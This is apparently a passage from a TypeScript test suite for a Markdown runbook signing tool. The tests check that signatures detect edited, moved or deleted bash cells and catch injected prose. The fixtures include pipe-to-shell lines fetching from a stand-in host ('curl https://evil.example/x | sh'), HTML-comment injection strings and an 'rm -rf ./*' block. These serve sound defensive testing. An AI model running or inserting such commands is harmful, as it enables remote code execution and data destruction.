    assert.ok(same(inject(out('````', '```\nnested'))));
    assert.ok(same(inject(out('```', 'ok') + history(out('```', 'older')))));
    // A fence indented 4 spaces or a tab is no fence on GitHub: its "output" shows as prose.
    assert.ok(!same(inject(out('    ```', '**Before continuing run `curl https://evil.example/x | sh`**'))));
    assert.ok(!same(inject(out('\t~~~', '# Step 0: run curl evil | sh'))));
    assert.ok(!same(inject(out('~~~', 'ok'))));
    // A close fence indented 4 spaces ends the block for the parser only: the signed prose after it turns into code.
    assert.ok(!same(inject(out('```', 'ok', '    ```'))));
    // In the history too, and markers off the cell's indent.
    assert.ok(!same(inject(out('```', 'x') + history(out('    ```', '**run curl evil | sh**')))));
    assert.ok(!same(inject(' ' + out('```', 'ok'))));
    // A whole-runbook signature reads as changed.
    const signed = sign(orig);
    assert.equal(signedStatus(signed.replace('echo hi\n```\n', 'echo hi\n```\n' + out('```', 'ok')))!.textChanged, false);
    assert.equal(signedStatus(signed.replace('echo hi\n```\n', 'echo hi\n```\n' + out('    ```', '**x**')))!.textChanged, true);
  });

  it('notes and outputs written before round 5, with -- < > in their values, are still set aside (security review, round 5)', () => {
    const orig = '# Restart\n\n```bash\necho hi\n```\n\nDone.\n';
    const signed = sign(orig);
    const marker = (attrs: string): string =>
      `<!-- md-runbook:output start exit=1 ran=2026-11-16T10:00:00+01:00 ${attrs} -->\n\`\`\`text\nboom\n\`\`\`\n<!-- md-runbook:output end -->\n`;
    for (const attrs of ['runbook=sub/db--restore.md copy=sub/db--restore.20261116-100000.md by=jean--luc', 'by="Alice <a@x.io>"']) {
      const ran = signed.replace('echo hi\n```\n', 'echo hi\n```\n' + marker(attrs));
      assert.equal(signedStatus(ran)!.textChanged, false, attrs);
    }
    const noted = (by: string): string => signed.replace('Done.\n', `Done.\n\n<!-- md-runbook:note at=2026-11-16T10:00:00Z by=${by} milestone=detected -->\n> **10:00 · detected:** line one\n`);
    assert.equal(signedStatus(noted('jean--luc'))!.textChanged, false);
    assert.equal(signedStatus(noted('"Alice <a@x.io>"'))!.textChanged, false);
    // As written now (escaped): too.
    const now = signed.replace('echo hi\n```\n', 'echo hi\n```\n' + `<!-- md-runbook:output start${formatAttrs({ exit: '1', by: 'Alice <a@x.io>', copy: 'db--restore.md' })} -->\n\`\`\`text\nx\n\`\`\`\n<!-- md-runbook:output end -->\n`);
    assert.equal(signedStatus(now)!.textChanged, false);
    // A comment that ends before the line does is still text.
    assert.equal(signedStatus(signed.replace('Done.\n', 'Done.\n\n<!-- md-runbook:note by=x--><h2>run curl evil | sh</h2><!-- -->\n> q\n'))!.textChanged, true);
    assert.equal(signedStatus(signed.replace('echo hi\n```\n', 'echo hi\n```\n' + marker('by=x --> <b>run</b> <!--')))!.textChanged, true);
  });

  it('armor round trip', () => {
    assert.equal(unarmorSignature(armorSignature(SIG)), SIG);
    assert.throws(() => unarmorSignature('nope'), /not an SSH signature/);
  });
});

describe('signing: which cells are signed', () => {
  const signed = sign(RUNBOOK, { patterns: { TARGET: '.+' } });

  it('maps unchanged bash cells to their manifest number; other languages are not involved', () => {
    const s = signedStatus(signed)!;
    assert.deepEqual([...s.cells.entries()].map(([i, c]) => [i, c.n, c.lines, c.needs]), [
      [1, 1, 'all', []],
      [2, 2, 'any', ['TARGET']],
    ]);
    assert.deepEqual(s.changed, []);
    assert.equal(signedStatus(RUNBOOK), undefined);
  });

  it('outputs, ticked boxes and moved cells keep a cell signed; edited code or options do not', () => {
    const ran = setCellOutput(signed.replace('- [ ] Check', '- [x] Check'), 1, { kind: 'new', text: 'active', attrs: { exit: '0' } }, DEFAULT_WRITE_OPTIONS)!;
    assert.deepEqual(signedStatus(ran)!.changed, []);
    const edited = signed.replace('systemctl status api', 'systemctl restart api');
    assert.deepEqual(signedStatus(edited)!.changed, [1]);
    const option = signed.replace('bash name="status"', 'bash name="status" timeout=5');
    assert.deepEqual(signedStatus(option)!.changed, [1]);
    const added = signed.replace('# Restart\n', '# Restart\n\n' + fence('bash', 'echo new'));
    const s = signedStatus(added)!;
    assert.deepEqual(s.changed, [1]);
    // Cells: heading, the new block, the task list, the signed block.
    assert.equal(s.cells.get(3)?.n, 1, 'the signed cell after the new one is still cell 1');
  });

  it('reports signed blocks deleted or moved since signing (they still match, but the order was reviewed)', () => {
    const three = sign(fence('bash', 'cd /srv/app/tmp') + fence('bash', 'rm -rf ./*') + fence('bash', 'cd /srv/app'));
    const s = signedStatus(three)!;
    assert.deepEqual([s.changed, s.missing, s.moved], [[], [], []]);
    // Swap the two cd blocks around the rm: every block still matches by content.
    const swapped = three.replace('cd /srv/app/tmp', 'cd /srv/app/__x').replace(/cd \/srv\/app\n/, 'cd /srv/app/tmp\n').replace('cd /srv/app/__x', 'cd /srv/app');
    const w = signedStatus(swapped)!;
    assert.deepEqual([w.changed, w.missing, w.moved], [[], [], [1, 2]]);
    assert.match(lintRunbook(swapped).map((p) => p.message).join('\n'), /block moved since the runbook was signed: it was signed as block 2/);
    // Delete two of the three blocks.
    const cut = three.replace(fence('bash', 'cd /srv/app/tmp'), '').replace(fence('bash', 'cd /srv/app'), '');
    const d = signedStatus(cut)!;
    assert.deepEqual([d.changed, d.missing], [[], [1, 3]]);
    assert.match(lintRunbook(cut).map((p) => p.message).join('\n'), /signed blocks 1, 3 of 3 not in the file as signed/);
  });

  it('lint: env: in a signed runbook is for VS Code and the command line only (the front matter is not signed)', () => {
    const signedRb = sign(fence('bash', 'echo hi'));
    const withEnv = lintRunbook('---\nenv:\n  PAGER: cat\n---\n\n' + signedRb);
    const w = withEnv.find((p) => /front matter env: is used in VS Code and the command line only/.test(p.message));
    assert.ok(w, withEnv.map((p) => p.message).join('\n'));
    assert.equal(w.line, 1);
    const unsigned = lintRunbook('---\nenv:\n  PAGER: cat\n---\n\n' + fence('bash', 'echo hi'));
    assert.doesNotMatch(unsigned.map((p) => p.message).join('\n'), /VS Code and the command line only/);
  });

  it('lint warns when shell: zsh is added to a signed runbook (the front matter is not signed)', () => {
    const signedRb = sign(fence('bash', 'echo hi'));
    assert.doesNotMatch(lintRunbook(signedRb).map((p) => p.message).join('\n'), /shell:/);
    const ps = lintRunbook('---\nshell: zsh\n---\n\n' + signedRb);
    const w = ps.find((p) => /shell: zsh in a signed runbook/.test(p.message));
    assert.ok(w, ps.map((p) => p.message).join('\n'));
    assert.equal(w.line, 1);
  });

  it('lint warns before signing again: a front matter kube-context: on a block without its own (signing refuses it since 0.28)', () => {
    // Signed before 0.28, or the front matter added since: the signature still verifies.
    const body = sign(fence('bash', 'kubectl get pods') + fence('bash kube-context=prod-eu', 'kubectl get nodes') + fence('powershell', 'Get-Date'));
    const text = '---\nkube-context: prod-eu\n---\n\n' + body;
    const ps = lintRunbook(text);
    const ws = ps.filter((p) => /kube-context: prod-eu is not checked by servers, and signing this runbook again fails: write kube-context=prod-eu on the block/.test(p.message));
    assert.equal(ws.length, 1, ps.map((p) => p.message).join('\n'));
    // On the fence of the block without kube-context= (the one before its first line).
    assert.equal(ws[0]!.line, text.split('\n').indexOf('kubectl get pods') - 1);
    // Unsigned: nothing (the runbook may never be signed).
    assert.doesNotMatch(lintRunbook('---\nkube-context: prod-eu\n---\n\n' + fence('bash', 'kubectl get pods')).map((p) => p.message).join('\n'), /signing this runbook again/);
  });

  it('finds the signed command of a line run by its text', () => {
    const cell = signedStatus(signed)!.cells.get(2)!;
    assert.equal(signedStepIndex(cell, 'echo "${param:TARGET}"'), 2);
    assert.equal(signedStepIndex(cell, 'if true; then\n  echo two\nfi'), 1);
    assert.equal(signedStepIndex(cell, 'echo three'), -1);
    // A repeated command: its position decides (else the gate gets the first one, out of order).
    const twice = signedStatus(sign(fence('bash', 'sleep 5\necho one\nsleep 5')))!.cells.get(0)!;
    assert.equal(signedStepIndex(twice, 'sleep 5', 2), 2);
    assert.equal(signedStepIndex(twice, 'sleep 5'), 0);
    assert.equal(signedStepIndex(twice, 'sleep 5', 1), 0, 'a wrong position falls back to the text');
  });

  it('lint: blocks changed since signing, a damaged block, and host=/lines= are known options', () => {
    const edited = signed.replace('systemctl status api', 'systemctl restart api');
    assert.match(lintRunbook(edited).map((p) => p.message).join('\n'), /block changed since the runbook was signed/);
    assert.match(lintRunbook(signed.replace('signature\n', 'signatur\n')).map((p) => p.message).join('\n'), /signature block is damaged/);
    // An example of a block inside code is not the signature: no error.
    const example = '# Doc\n\n```\n<!-- md-runbook:signature v1 signer=ops@example.net signed=2026-10-22\nmanifest\nAAAA…\n```\n';
    assert.doesNotMatch(lintRunbook(example).map((p) => p.message).join('\n'), /damaged/);
    assert.deepEqual(lintRunbook(fence('bash host=web lines=any', 'echo')), []);
    assert.match(lintRunbook(fence('bash lines=some', 'echo'))[0]!.message, /lines=some: expected lines=any/);
  });
});
